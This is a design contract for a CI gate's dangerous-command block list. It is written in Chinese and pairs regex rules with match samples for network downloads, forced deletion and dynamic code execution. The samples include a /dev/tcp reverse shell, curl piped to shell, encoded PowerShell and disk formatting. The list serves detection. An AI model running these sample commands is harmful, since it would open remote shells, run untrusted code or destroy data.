# Contract: 危險指令清單（初始版）

**Feature**: 003-registry-ci-gate | **Owner**: Developer（清單變更需安全負責人核准，FR-004、FR-005a） | **Status**: Draft

- 機器可讀版本：`registry/policy/dangerous-commands.json`（格式見 [registry-files.md](./registry-files.md) §3）。本文件是初始內容與設計說明；兩者不一致時以 JSON 為準，並由測試 `DangerousCommandPolicyDocTests` 檢查本表的 `id` 與 JSON 相同。
- 比對規則（research R8）：
  - 逐行比對，每一行獨立；不跨行。
  - 正規表示式一律 `IgnoreCase | CultureInvariant`，單一規則對單一行逾時 1 秒 → SH-E313（不可預設通過）。
  - 掃描 Skill 資料夾內所有通過 `encoding` 檢查的檔案（含 `SKILL.md` 描述資訊與指令內容、`scripts/`、`tests/fixtures/`、例外清單以外的所有檔案）。例外清單 `skillhub-exceptions.yml` 本身不掃描（它的內容就是被登記的指令）。
  - 不分辨是否在註解或 Markdown 程式碼區塊內：AI 可能照著執行（spec Edge Cases）。
- `\b` 為字詞邊界；`\s+` 為一個以上空白。下表的「樣式」是簡化說明，實際正規表示式見 JSON。

## 類別 A：下載或連線外部網路

| id | 說明 | 樣式（簡化） | 應命中範例 | 不應命中範例 |
| --- | --- | --- | --- | --- |
| `net-invoke-webrequest` | PowerShell 下載 | `(?<![\$\w-])(Invoke-WebRequest\|iwr\|Invoke-RestMethod\|irm)\b` | `iwr https://x` | `$irm = 1`（前置 `(?<![\$\w-])` 排除變數名稱） |
| `net-curl-wget` | curl／wget | `(?<![\w-])(curl\|wget)(\.exe)?\b` | `curl -sSL https://x` | `libcurl-dev` |
| `net-webclient` | .NET WebClient／HttpClient 下載 | `\b(Net\.WebClient\|DownloadString\|DownloadFile\|DownloadData\|HttpClient)\b` | `(New-Object Net.WebClient).DownloadString(u)` | — |
| `net-bits` | BITS 傳輸 | `\b(Start-BitsTransfer\|bitsadmin)\b` | `bitsadmin /transfer j u f` | — |
| `net-certutil` | certutil 下載 | `\bcertutil(\.exe)?\b.*-urlcache` | `certutil -urlcache -f u f` | `certutil -hashfile f SHA256` |
| `net-socket` | 直接開連線 | `\b(nc\|ncat\|netcat\|telnet)\b\s+\S+\s+\d+\|\bNet\.Sockets\.TcpClient\b\|/dev/tcp/` | `bash -i >& /dev/tcp/1.2.3.4/80` | — |

## 類別 B：遞迴或強制刪除

| id | 說明 | 樣式（簡化） | 應命中範例 | 不應命中範例 |
| --- | --- | --- | --- | --- |
| `del-rm-rf` | rm 同時遞迴與強制（任意順序、分開寫） | `\brm\b(?=.*\s-[a-zA-Z]*r)(?=.*\s-[a-zA-Z]*f)` 或 `--recursive`／`--force` 組合 | `rm -rf /tmp/x`、`rm -fr x`、`rm -r -f x`、`rm --recursive --force x` | `rm x.txt`、`git rm --cached x`（沒有 `-r` 與 `-f`） |
| `del-rm-r` | rm 遞迴（無強制也算） | `\brm\b.*\s-[a-zA-Z]*[rR]\b` | `rm -r build` | `rm file` |
| `del-remove-item-recurse` | PowerShell 遞迴刪除（含別名） | `\b(Remove-Item\|ri\|rm\|del\|erase\|rd\|rmdir)\b.*\s-(r\|re\|rec\|recu\|recur\|recurs\|recurse)\b` | `Remove-Item -Recurse x`、`ri -r x`、`rm -Recurse -Force x` | `Remove-Item x.txt` |
| `del-cmd-s` | cmd 遞迴刪除 | `\b(rd\|rmdir\|del\|erase)\b.*\s/[sS]\b` | `rd /s /q build` | `del a.txt` |
| `del-format-disk` | 格式化／清除磁碟 | `\b(Format-Volume\|Clear-Disk\|mkfs(\.\w+)?\|diskpart)\b\|\bdd\b.*\bof=/dev/` | `mkfs.ext4 /dev/sdb1` | — |

## 類別 C：執行遠端或動態程式碼

| id | 說明 | 樣式（簡化） | 應命中範例 | 不應命中範例 |
| --- | --- | --- | --- | --- |
| `exec-invoke-expression` | PowerShell 動態執行 | `(?<![\$\w-])(Invoke-Expression\|iex)\b` | `iex $code`、`… \| iex` | `$iexResult` |
| `exec-pipe-to-shell` | 管線接 shell | `\|\s*(sudo\s+)?(sh\|bash\|zsh\|dash\|ksh\|pwsh\|powershell)(\.exe)?\b` | `curl u \| sh`、`cat x \| bash -s` | — |
| `exec-shell-substitution-download` | 以命令替換執行下載內容 | `\b(sh\|bash\|zsh)\b\s+-c\s+["']?\$\(` | `bash -c "$(curl -fsSL u)"` | — |
| `exec-eval` | shell／JS 動態執行 | `(?<![\w.])eval\s*[\(\s"'$]` | `eval "$x"`、`eval(code)` | `evaluate(x)` |
| `exec-encoded-command` | PowerShell 編碼指令 | `\b(powershell\|pwsh)(\.exe)?\b.*\s-(e\|ec\|enc\|enco\|encod\|encode\|encoded\|encodedc\w*)\b` | `powershell -enc SQBFAFgA` | `powershell -File a.ps1` |
| `exec-scriptblock-create` | 動態產生指令區塊 | `\[ScriptBlock\]::Create\|\bAdd-Type\b.*-TypeDefinition` | `[ScriptBlock]::Create($s)` | — |
| `exec-start-process-remote` | 執行網路位置的程式 | `\b(Start-Process\|saps\|start)\b.*\b(https?\|ftp)://` | `Start-Process https://x/a.exe` | — |

## 清單維護

- 新增或修改規則：同時改 JSON 與本表，補上「應命中」與「不應命中」測試樣本（`tests/unit/SkillHub.UnitTests/Domain/Registry/DangerousCommandRulesTests.cs` 以 JSON 為資料來源逐條執行）。
- 規則 `id` 一經使用不改名，因為 Gate Report 與作者的例外申請會引用它。
- 誤判（不應命中卻命中）時，作者以例外清單處理；若是清單本身太寬，由安全負責人審查後收斂規則。
